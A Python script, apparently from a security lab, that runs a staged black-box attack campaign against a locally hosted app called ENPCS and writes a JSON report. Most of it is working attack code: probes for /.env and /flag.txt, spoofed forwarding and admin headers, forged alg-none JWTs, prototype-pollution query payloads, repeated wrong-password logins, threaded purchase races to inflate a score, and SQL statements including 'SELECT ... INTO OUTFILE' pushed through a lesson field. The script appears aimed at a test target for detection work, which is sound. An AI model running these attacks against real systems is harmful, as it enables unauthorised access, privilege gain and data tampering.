"""Run a broad black-box attack campaign against a fresh ENPCS capture.

The campaign covers reconnaissance, header manipulation, prototype overrides,
JWT/authentication fuzzing, validation errors, concurrent purchase races,
SQL statement/outfile attempts, error bursts, and a final validation check. It
never prints tokens, flags, raw payloads, credentials, or response bodies.

Run against a freshly started ENPCS capture:

    python3 labs/enpcs/blackbox_campaign.py --report /tmp/opencode/enpcs-pentest.json
"""

from __future__ import annotations

import argparse
import base64
from collections import Counter
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
import json
import re
import sys
import threading
import time
from http.client import HTTPConnection
from urllib.parse import quote, urlencode


def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def unsigned_token(alg: str) -> str:
    header = b64url(json.dumps({"alg": alg, "typ": "JWT"}, separators=(",", ":")).encode())
    payload = b64url(json.dumps({
        "sub": "pentest",
        "username": "pentest",
        "exp": int(time.time()) + 3600,
    }).encode())
    return f"{header}.{payload}.AAAA"


@dataclass
class Response:
    status: int
    payload: object
    headers: dict


class Client:
    def __init__(self, port: int):
        self.port = port

    def request(self, method, path, body=None, headers=None, token=None, timeout=30):
        hdrs = dict(headers or {})
        data = None
        if body is not None:
            if isinstance(body, bytes):
                data = body
            elif isinstance(body, str):
                data = body.encode()
            else:
                data = json.dumps(body).encode()
                hdrs.setdefault("Content-Type", "application/json")
        if token:
            hdrs["Authorization"] = f"Bearer {token}"
        connection = HTTPConnection("127.0.0.1", self.port, timeout=timeout)
        try:
            connection.request(method, path, body=data, headers=hdrs)
            response = connection.getresponse()
            raw = response.read()
            status = response.status
            response_headers = {key.lower(): value for key, value in response.getheaders()}
        finally:
            connection.close()
        try:
            payload = json.loads(raw) if raw else None
        except ValueError:
            payload = raw.decode("utf-8", "replace")
        return Response(status, payload, response_headers)


class Campaign:
    def __init__(self, port):
        self.client = Client(port)
        self.port = port
        self.stages = []
        self.tokens = {}
        self.trigger_keys = []
        self.tetouani_index = 7
        self.request_count = 0

    def observe(self, response, counts):
        counts[response.status] += 1
        self.request_count += 1
        return response

    def run_stage(self, name, function):
        before = self.request_count
        stage = {"name": name}
        try:
            details = function() or {}
            stage.update({"ok": True, "details": details})
        except Exception as error:
            stage.update({"ok": False, "error": f"{type(error).__name__}: {error}"})
        stage["requests"] = self.request_count - before
        self.stages.append(stage)
        return stage

    # --- recon -----------------------------------------------------------
    def stage_recon(self):
        counts = Counter()
        home = self.observe(self.client.request("GET", "/"), counts)
        assets = re.findall(r'src="([^"]+\.js)"', home.payload or "")
        discovered = set()
        for asset in assets[:4]:
            response = self.observe(self.client.request("GET", asset), counts)
            if isinstance(response.payload, str):
                discovered.update(re.findall(r"/api/[A-Za-z0-9_/-]+", response.payload))
        paths = [
            "/game", "/store", "/robots.txt", "/api/me", "/api/architect/lessons",
            "/api/challenge?seed=1", "/api/validate", "/api/auth/login",
            "/api/store/buy", "/api/feed", "/.env", "/openapi.json", "/docs",
            "/flag.txt",
        ]
        for path in paths:
            self.observe(self.client.request("GET", path), counts)
        for method, path in (
            ("OPTIONS", "/"), ("OPTIONS", "/api/auth/login"),
            ("HEAD", "/"), ("GET", "/api/store/buy"),
        ):
            self.observe(self.client.request(method, path), counts)
        return {
            "statuses": dict(sorted(counts.items())),
            "js_assets": len(assets),
            "endpoints_discovered": len(discovered),
        }

    def stage_header_probe(self):
        counts = Counter()
        probes = [
            {"X-Forwarded-For": "127.0.0.1"},
            {"X-Real-IP": "127.0.0.1"},
            {"X-Original-URL": "/api/me"},
            {"X-Rewrite-URL": "/api/me"},
            {"X-HTTP-Method-Override": "GET"},
            {"X-Admin": "true"},
            {"X-Forwarded-User": "admin"},
            {"X-API-Key": "pentest"},
            {"Authorization": "Basic cGVudGVzdDpwZW50ZXN0"},
        ]
        for headers in probes:
            self.observe(self.client.request("GET", "/api/me", headers=headers), counts)
        return {"statuses": dict(sorted(counts.items()))}

    def stage_access_denial(self):
        counts = Counter()
        for _ in range(4):
            self.observe(self.client.request("GET", "/api/me"), counts)
            self.observe(self.client.request("GET", "/api/architect/lessons"), counts)
        tokens = [
            unsigned_token("none"),
            unsigned_token("RS256"),
            unsigned_token("HS384"),
            "abc.def.ghi",
            "a" * 4300,
        ]
        observations = 0
        for token in tokens:
            response = self.client.request(
                "GET", "/api/me", headers={"Authorization": f"Bearer {token}"}
            )
            self.observe(response, counts)
            if response.status == 401:
                observations += 1
        return {
            "statuses": dict(sorted(counts.items())),
            "rejected_token_probes": observations,
        }

    def stage_bad_request(self):
        counts = Counter()
        for index in range(25):
            self.observe(
                self.client.request("GET", f"/api/challenge?seed=pentest-invalid-{index}"),
                counts,
            )
        for _ in range(5):
            self.observe(self.client.request("POST", "/api/validate", body={}), counts)
        return {"statuses": dict(sorted(counts.items()))}

    def stage_prototype_overrides(self):
        counts = Counter()
        presets = [
            {"__proto__": {"m": 1, "b": 0, "noise": 0, "lr": 0.15}},
            {"theme": {"constructor": {"prototype": {"polluted": True}}}},
            {"prototype": {"admin": True, "x": 1}},
            {"theme": [{"__proto__": {"nested": 1}}]},
        ]
        accepted = 0
        for index, preset in enumerate(presets):
            encoded = quote(json.dumps(preset, separators=(",", ":")), safe="")
            key = "preset" if index % 2 == 0 else "preference"
            path = f"/game?{key}={encoded}"
            response = self.observe(self.client.request("GET", path), counts)
            if response.status == 200:
                accepted += 1
        self.observe(self.client.request("GET", "/game?preset=not-json"), counts)
        return {"statuses": dict(sorted(counts.items())), "accepted_overrides": accepted}

    # --- accounts and auth fuzz -----------------------------------------
    def register_or_login(self, username, password="Passw0rd!"):
        created = self.client.request(
            "POST", "/api/auth/register", body={"username": username, "password": password}
        )
        if created.status == 201 and isinstance(created.payload, dict):
            return created.payload["token"]
        if created.status == 409:
            login = self.client.request(
                "POST", "/api/auth/login", body={"username": username, "password": password}
            )
            if login.status == 200 and isinstance(login.payload, dict):
                return login.payload["token"]
        raise AssertionError(f"could not establish account {username}: HTTP {created.status}")

    def stage_account_fuzz(self):
        counts = Counter()
        self.tokens["racer_one"] = self.register_or_login("pentest_racer_one")
        self.tokens["racer_two"] = self.register_or_login("pentest_racer_two")
        for body in (
            {"username": "x", "password": "Passw0rd!"},
            {"username": "pentest_racer_one", "password": "Passw0rd!"},
            {"username": "valid_name", "password": "123"},
            {"username": "valid_name", "password": "x" * 80},
        ):
            self.observe(self.client.request("POST", "/api/auth/register", body=body), counts)
        self.observe(
            self.client.request(
                "POST", "/api/auth/register", body=b"{bad", headers={"Content-Type": "application/json"}
            ),
            counts,
        )
        for _ in range(6):
            self.observe(
                self.client.request(
                    "POST", "/api/auth/login",
                    body={"username": "pentest_racer_one", "password": "wrong-password"},
                ),
                counts,
            )
        return {"statuses": dict(sorted(counts.items())), "accounts": list(self.tokens)}

    # --- concurrent purchase race ---------------------------------------
    def race_pair(self, token):
        barrier = threading.Barrier(2)

        def buy(item_id):
            barrier.wait(timeout=5)
            return self.client.request(
                "POST", "/api/store/buy", body={"item_id": item_id}, token=token
            )

        with ThreadPoolExecutor(max_workers=2) as pool:
            apple = pool.submit(buy, "apple")
            drink = pool.submit(buy, "drink")
            return apple.result(), drink.result()

    def stage_purchase_races(self):
        counts = Counter()
        for account in ("racer_one", "racer_two"):
            token = self.tokens[account]
            for _ in range(10):
                apple, drink = self.race_pair(token)
                self.observe(apple, counts)
                self.observe(drink, counts)
                if apple.status != 200 or drink.status != 200:
                    raise AssertionError(
                        f"race pair failed for {account}: {apple.status}/{drink.status}"
                    )
                self.observe(
                    self.client.request("POST", "/api/feed", body={"item_id": "apple"}, token=token),
                    counts,
                )
                self.observe(
                    self.client.request("POST", "/api/feed", body={"item_id": "drink"}, token=token),
                    counts,
                )
            # Spend the remaining bits and feed to reach the Architect threshold.
            for item_id in ("apple", "carrot"):
                self.observe(
                    self.client.request("POST", "/api/store/buy", body={"item_id": item_id}, token=token),
                    counts,
                )
                self.observe(
                    self.client.request("POST", "/api/feed", body={"item_id": item_id}, token=token),
                    counts,
                )
            me = self.observe(
                self.client.request("GET", "/api/me", token=token), counts
            )
            if me.status != 200 or not isinstance(me.payload, dict) or me.payload.get("score", 0) < 200:
                raise AssertionError(f"{account} did not reach Architect rank")
        # Error-path probes after spending the balance.
        for body in ({"item_id": "apple"}, {"item_id": "unknown_item"}):
            self.observe(
                self.client.request("POST", "/api/store/buy", body=body, token=self.tokens["racer_one"]),
                counts,
            )
        return {"statuses": dict(sorted(counts.items())), "race_pairs": 20}

    # --- SQL and outfile attempts ---------------------------------------
    def discover_architect_metadata(self, token):
        lessons = self.client.request("GET", "/api/architect/lessons", token=token)
        if lessons.status != 200 or not isinstance(lessons.payload, dict):
            raise AssertionError(f"architect lessons unavailable: HTTP {lessons.status}")
        names = lessons.payload.get("names") or []
        actions = lessons.payload.get("actions") or []
        if "TETOUANI" in names:
            self.tetouani_index = names.index("TETOUANI")
        keys = [item.get("key") for item in actions if isinstance(item, dict) and item.get("key")]
        if keys:
            self.trigger_keys = keys
        return len(lessons.payload.get("lessons") or [])

    def send_lesson(self, token, phrase, trigger, counts, npc_index=None):
        index = self.tetouani_index if npc_index is None else npc_index
        response = self.client.request(
            "POST", "/api/architect/lessons",
            body={"npc_index": index, "trigger": trigger, "phrase": phrase},
            token=token,
        )
        self.observe(response, counts)
        return response

    def stage_sql_and_outfile(self):
        counts = Counter()
        phrase_limit = 100
        for account_index, account in enumerate(("racer_one", "racer_two")):
            token = self.tokens[account]
            lesson_count = self.discover_architect_metadata(token)
            triggers = self.trigger_keys or ["eat_apple", "drink_drink", "eat_carrot"]
            # First account performs four error-bearing queries to trigger 5xx review.
            if account_index == 0:
                for index in range(4):
                    phrase = f"SELECT * FROM missing_pentest_table_{index}"
                    if len(phrase) <= phrase_limit:
                        self.send_lesson(token, phrase, triggers[0], counts)
            # Successful SELECT/UPDATE statements produce the SQL statement burst.
            probes = ["SELECT 1", "SELECT 2", "UPDATE enpc_lessons SET phrase=phrase WHERE 1=0"]
            for index, phrase in enumerate(probes):
                self.send_lesson(token, phrase, triggers[index % len(triggers)], counts)
            # Outfile writes create correlated file_write + SQL events.
            writes = 3 if account_index == 0 else 2
            for index in range(writes):
                phrase = f"SELECT {101 + index} INTO OUTFILE 'flag.txt'"
                self.send_lesson(token, phrase, triggers[index % len(triggers)], counts)

        # Demonstrate the outfile overwrite with a valid challenge submission.
        seed = 90210
        challenge = self.observe(
            self.client.request("GET", f"/api/challenge?seed={seed}"), counts
        )
        if challenge.status != 200 or not isinstance(challenge.payload, dict):
            raise AssertionError("challenge endpoint failed")
        validation_body = {
            "positions": [[0, 0], [50, 50], [100, 100], [150, 150], [200, 200]],
            "model": {"m": 1, "b": 0, "noise": 0, "lr": 0.15},
            "stage": {"w": 400, "h": 400},
            "seed": seed,
            "challengeToken": challenge.payload["token"],
        }
        validation = self.observe(
            self.client.request("POST", "/api/validate", body=validation_body), counts
        )
        success = isinstance(validation.payload, dict) and validation.payload.get("success") is True
        if validation.status != 200 or not success:
            raise AssertionError(f"post-exploit validation failed: HTTP {validation.status}")
        return {
            "statuses": dict(sorted(counts.items())),
            "architect_lessons_rows": lesson_count,
            "validation_success": success,
        }

    def stage_method_fuzz(self):
        counts = Counter()
        token = self.tokens.get("racer_one")
        for method, path in (
            ("PUT", "/api/me"), ("DELETE", "/api/me"), ("PATCH", "/api/me"),
            ("POST", "/api/me"), ("GET", "/api/store/buy"), ("POST", "/api/me"),
        ):
            self.observe(self.client.request(method, path, token=token), counts)
        self.observe(self.client.request("TRACE", "/"), counts)
        return {"statuses": dict(sorted(counts.items()))}

    def run(self):
        stages = [
            ("recon", self.stage_recon),
            ("header_probe", self.stage_header_probe),
            ("access_denial", self.stage_access_denial),
            ("bad_request", self.stage_bad_request),
            ("prototype_overrides", self.stage_prototype_overrides),
            ("account_fuzz", self.stage_account_fuzz),
            ("purchase_races", self.stage_purchase_races),
            ("sql_and_outfile", self.stage_sql_and_outfile),
            ("method_fuzz", self.stage_method_fuzz),
        ]
        for name, function in stages:
            self.run_stage(name, function)
        return {
            "ok": all(stage["ok"] for stage in self.stages),
            "port": self.port,
            "total_requests": self.request_count,
            "stages": self.stages,
        }


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--port", type=int, default=8090)
    parser.add_argument("--report", help="write the JSON summary to this path")
    args = parser.parse_args()
    report = Campaign(args.port).run()
    text = json.dumps(report, indent=2)
    if args.report:
        with open(args.report, "w", encoding="utf-8") as output:
            output.write(text + "\n")
    print(text)
    return 0 if report["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
